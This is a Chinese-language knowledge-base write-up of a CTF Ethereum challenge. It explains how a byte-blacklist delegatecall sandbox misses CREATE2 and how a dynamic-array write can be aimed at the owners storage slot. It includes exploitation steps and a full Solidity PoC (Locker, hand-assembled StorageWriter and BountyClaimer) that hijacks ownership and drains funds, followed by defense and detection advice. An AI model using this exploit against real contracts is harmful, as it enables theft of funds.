---
id: blockchain-solidity-delegatecall-sandbox-opcode-byte-blacklist-bypass-create2-storage-write-owner
title: EVM delegatecall 沙箱按「代码字节」黑名单封 opcode：CREATE2(0xF5) 漏网 + 动态数组槽偏移 write-what-where 改 owners，成为 owner 后 delegatecall 手写汇编合约提权
type: scenario
domain: blockchain
path: blockchain/solidity
technique: evm-delegatecall-sandbox-byte-blacklist-create2-storage-array-offset-owner
tags:
- blockchain
- ethereum
- evm
- solidity
- delegatecall
- create2
- sandbox
- storage-collision
- arbitrary-write
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1296
  verified_at: '2026-12-15T07:36:15+08:00'
  notes: 已对照原文核对：反编译函数的 selector、write_what_where_gadget 越界写 owners、fun_sandbox 按代码字节黑名单（0xf0/f1/f2/f4/fa/ff）与 CREATE2 0xF5 漏网、StorageWriter/Locker/BountyClaimer 汇编与 keccak 值均与原文一致；已从 aliases 删除题目名（出处见 verify.json）；原文未标注受影响版本，未 set-versions。
url: /docs/blockchain/solidity/blockchain-solidity-delegatecall-sandbox-opcode-byte-blacklist-bypass-create2-storage-write-owner/
draft: false
kb_aliases:
- delegatecall 沙箱绕过
- opcode 字节黑名单
- CREATE2 绕黑名单
- write_what_where_gadget
- 动态数组槽偏移写 owners
- EVM 沙箱
---

## 一句话结论

一个「只有 owners 能调用」的 delegatecall 沙箱合约把目标合约代码的**每个字节**和黑名单 {0xF0,0xF1,0xF2,0xF4,0xFA,0xFF}（CREATE/CALL/CALLCODE/DELEGATECALL/STATICCALL/SELFDESTRUCT）比对，却漏了 0xF5（CREATE2）；同时它的 `write_what_where_gadget(uint value, uint index)` 用动态数组下标写 storage，把 index 取 `keccak256(1)-keccak256(0)` 就能把写入落点挪到 `owners[0]` 的槽（两个动态数组的 element 槽 = keccak(声明槽)+index）——于是先把 `owners[0]` 写成自己、通过 `msg.sender == owners[i]` 检查，再用完全手写的汇编字节码（不含黑名单字节，需要时用算术算出 0xFF 等）delegatecall：执行 CREATE2 创建带 `selfdestruct(tx.origin)` 的子弹合约，绕过没被列入黑名单的 CREATE2 把合约资金/所有权转走。

## 原理

- **合约与入口**：合约未验证，反编译（contract-library）得 4 个函数：`owners(uint256)`（0x25e7c27）读 `stor_owners`；`fun_sandbox(address)`（0x2918435f）；`write_what_where_gadget(uint256,uint256)`（0x4214352d）；`0x74e3fb3e`（读 `stor_write_what_where_gadget[i]` 返回）。storage[0x0] 为 `uint256[] stor_write_what_where_gadget`，storage[0x1] 为 `uint256[] stor_owners`（初始 owners[0]=0xf339...）。
- **write-what-where（越界到相邻 storage 数组）**：`write_what_where_gadget` 逻辑是 `require(!msg.value); require(msg.data.length-4>=0x40); value=data[0x131]; index=data[0x131+32]; require(index < stor_write_what_where_gadget.length); stor_write_what_where_gadget[index]=value`。Solidity 动态数组的元素槽是 `keccak256(声明槽)+index`：`stor_write_what_where_gadget` 声明槽 0（元素起于 keccak(0)）、`stor_owners` 声明槽 1（元素起于 keccak(1)）。取 `index = keccak256(1) - keccak256(0)`，`stor_write_what_where_gadget[index]` 的落点正好是 `stor_owners[0]` 槽 → 把 owners[0] 写成任意值（原文 Locker 用 `uint(address(this))` 把合约自己变成 owner）；原文成功利用说明 length 检查在部署状态下可通过。
- **沙箱检查的是字节不是指令**：`fun_sandbox(address target)` 先遍历 `stor_owners` 检查 `msg.sender == owners[i]`（任一命中 `foundOwner=true`，require(foundOwner)）；然后 `EXTCODECOPY(target→内存)` 拿到目标代码，逐字节检查每个字节 `!= 0xf0/0xf1/0xf2/0xf4/0xfa/0xff`（黑名单 opcode：CREATE、CALL、CALLCODE、DELEGATECALL、STATICCALL、SELFDESTRUCT），全部通过才 `address(target).delegatecall(...)`。因为它是按**字节**比对，任何立即数里出现这些值都算违规，所以只能用**手写汇编字节码**（`assembly { mstore(...); return(...) }` 拼出的 init/runtime 代码）来构造 payload。
- **0xF5（CREATE2）漏网**：Constantinople 硬分叉（EIP-1014）引入的 CREATE2 操作码位于 0xF5，不在黑名单里。手写汇编里用 CREATE2 创建只含 `selfdestruct(tx.origin)` 的子弹合约并把余额转过去（`BountyClaimer`: `mstore(0x00, 0x6132fe6001013452346004601c3031f5); return(0x10,0x20)`，其中用 `0x32FE + 0x01` 的算术拼出需要的字节、避开 0xFF 字面量），从而在没有「转账函数」的情况下转走资金。
- **delegatecall 的存储上下文**：沙箱的 `delegatecall` 在本合约 storage 上执行目标代码——手写 `StorageWriter` 的 runtime（`assembly { mstore(0x00, 0x348055327f...); mstore(0x20, 0xbe2b7fa0cf6...); return(0x00,0x40) }`，伪代码 `someArray.length=0; owners[0]=tx.origin;`）一执行就能把 owner 改成 `tx.origin` 自己的地址。
- **Locker 全流程**：Locker 构造器里 `require(tx.origin == 自己)` → `.call(0x4214352d, address(this), keccak(1)-keccak(0))` 改 owners[0]=Locker → `new StorageWriter()` → `.call(0x2918435f, locker)` 通过 owner 检查/黑名单检查并 delegatecall → `require(CTF.owners(0)==tx.origin)` → `selfdestruct(tx.origin)`。

## 触发条件

- 合约提供「仅 owner 可 delegatecall」的沙箱，且黑名单是按字节比对固定 opcode 集合（漏掉 CREATE2 0xF5 或其它新 opcode）。
- 存在可按用户索引写 storage 的动态数组函数（写入槽 = keccak(声明槽)+index，可变相越界到其它 storage 变量/数组）。
- 黑名单按字节检查意味着常数里的黑名单字节也被禁，需手写汇编构造合法字节码（含算术生成被禁字节）。
- 能发交易调用合约（自建攻击合约在构造器里链式调用）。

## 利用步骤

1. 反编译未验证合约（contract-library），得到 selector 与函数语义：`write_what_where_gadget(uint,uint)`、`fun_sandbox(address)`、`owners(uint)`。
2. 计算各动态数组元素起始槽：`keccak(0)` 与 `keccak(1)`；构造 `index = keccak(1) - keccak(0)`。
3. 写攻击合约 Locker：构造器里 `require(tx.origin == 你)`；用 `abi.encodeWithSelector(0x4214352d, uint(address(this)), uint(keccak(1)-keccak(0)))` 调 write_what_where_gadget → `owners[0] = Locker 地址`。
4. 部署手写汇编 `StorageWriter`（`mstore(...)` + `return(0x00,0x40)` 产出 0x40 字节 runtime，避免 0xf0/f1/f2/f4/fa/ff 字节）；`fun_sandbox(StorageWriter)` → owner 检查通过、字节检查通过。
5. delegatecall 执行 StorageWriter runtime：在沙箱合约 storage 上执行 `owners[0] = tx.origin`，`require(CTF.owners(0)==tx.origin)` 确认成功。
6. 用 CREATE2（0xF5）构造 `BountyClaimer`：手写字节码 `0x6132fe6001013452346004601c3031f5`（用 `0x32fe+1` 等算术生成 0xFF 字节）创建带 `selfdestruct(tx.origin)` 的子弹合约并转走余额；最后 `selfdestruct(tx.origin)`。

## PoC

```solidity
// 原文攻击合约（Solidity 0.5）
contract StorageWriter {
    constructor() public payable {
        assembly {
            mstore(0x00, 0x348055327f0b10e2d527612073b26eecdfd717e6a320cf44b4afac2b0732d9fc)
            mstore(0x20, 0xbe2b7fa0cf601002600601550000000000000000000000000000000000000000)
            return(0x00, 0x40)
        }
    }
}

contract Locker {
    CTFAPI private constant CTF = CTFAPI(0x68Cb858247ef5c4A0D0Cde9d6F68Dce93e49c02A);

    constructor() public payable {
        require(tx.origin == 0x5CD5e9e5D251bF23c7238d1972e45A707594F2A0);

        bool result;
        // 1) owners[0] = address(this)
        (result, ) = address(CTF).call(abi.encodeWithSelector(
            0x4214352d,
            uint(address(this)),
            uint(0xb10e2d527612073b26eecdfd717e6a320cf44b4afac2b0732d9fcbe2b7fa0cf6
               - 0x290decd9548b62a8d60345a988386fc84ba6bc95484008f6362f93160ef3e563)
        ));
        require(result);
        // 2) 部署手写汇编 StorageWriter
        StorageWriter locker = new StorageWriter();
        // 3) delegatecall
        (result, ) = address(CTF).call(abi.encodeWithSelector(0x2918435f, locker));
        require(result);
        // 4) 确认 owner 已变成 tx.origin
        require(CTF.owners(0) == tx.origin);
        selfdestruct(tx.origin);
    }
}

contract BountyClaimer {
    constructor() public payable {
        assembly {
            mstore(0x00, 0x6132fe6001013452346004601c3031f5)
            return(0x10, 0x20)
        }
    }
}
```

关键数字：`keccak256(0x00)` = 0x290decd9548b62a8d60345a988386fc84ba6bc95484008f6362f93160ef3e563，`keccak256(0x01)` = 0xb10e2d527612073b26eecdfd717e6a320cf44b4afac2b0732d9fcbe2b7fa0cf6。

## 变体与关联

- 同「动态数组索引越界写相邻 storage 槽」：[[blockchain-solidity-array-length-underflow-arbitrary-storage-owner]]、[[blockchain-solidity-uninitialized-storage-pointer-slot0-overwrite]]。
- 同「delegatecall 沙箱 / 黑名单」：[[blockchain-solidity-delegatecall-library-slot0-owner-hijack]]、[[blockchain-solidity-fallback-delegatecall-storage-collision-owner-hijack]]、[[blockchain-solidity-user-supplied-ca-contract-delegatecall-return-trust]]。
- CREATE2 相关：[[blockchain-solidity-create-address-precompute-public-selfdestruct]]、[[blockchain-solidity-gov-vote-transfer-double-count-selfdestruct-create-reuse]]。
- 反编译方法：[[blockchain-solidity-online-decompiler-pseudocode-source-recovery]]、[[blockchain-solidity-unverified-contract-raw-calldata-interaction]]。
- 变体：黑名单按字节检查时，任何 opcode 的新增字节（CREATE2 0xF5 等）都可能漏；常数里被禁字节可用 PUSH/算术拼出来（0x32FE+0x01 生成 0xFF）；沙箱若是 `call` 而非 `delegatecall` 则无法改沙箱自身 storage，要换思路。
- 边界：黑名单若改为「反汇编后判 opcode」或补上 0xF5 则不成立；owners 数组非动态/无越界数组写则不能自升 owner；原文为 CTF 题（测试链），未标运行环境版本号。

## 检测与防御

- 修复：黑名单改为对 EVM opcode 解码后的判定并覆盖所有 call/create/selfdestruct 类 opcode；不要只按字节比对；动态数组下标严格用 `require(index < array.length)` 且不要在同一合约里混用可越界数组写；沙箱改为 `call` 并做状态隔离（不要 `delegatecall` 到用户合约）。
- 加固：不要在 `delegatecall` 目标里允许用户可控代码；使用白名单合约地址而非黑名单字节；对可写 storage 的函数做访问控制与参数校验。
- 检测：交易里出现 `delegatecall` 到含 CREATE2（0xF5）字节码的新部署合约；同一合约 storage 槽 `owners` 被非预期写入；`owners[i] == 攻击者地址` 后紧跟 delegatecall 至新合约。
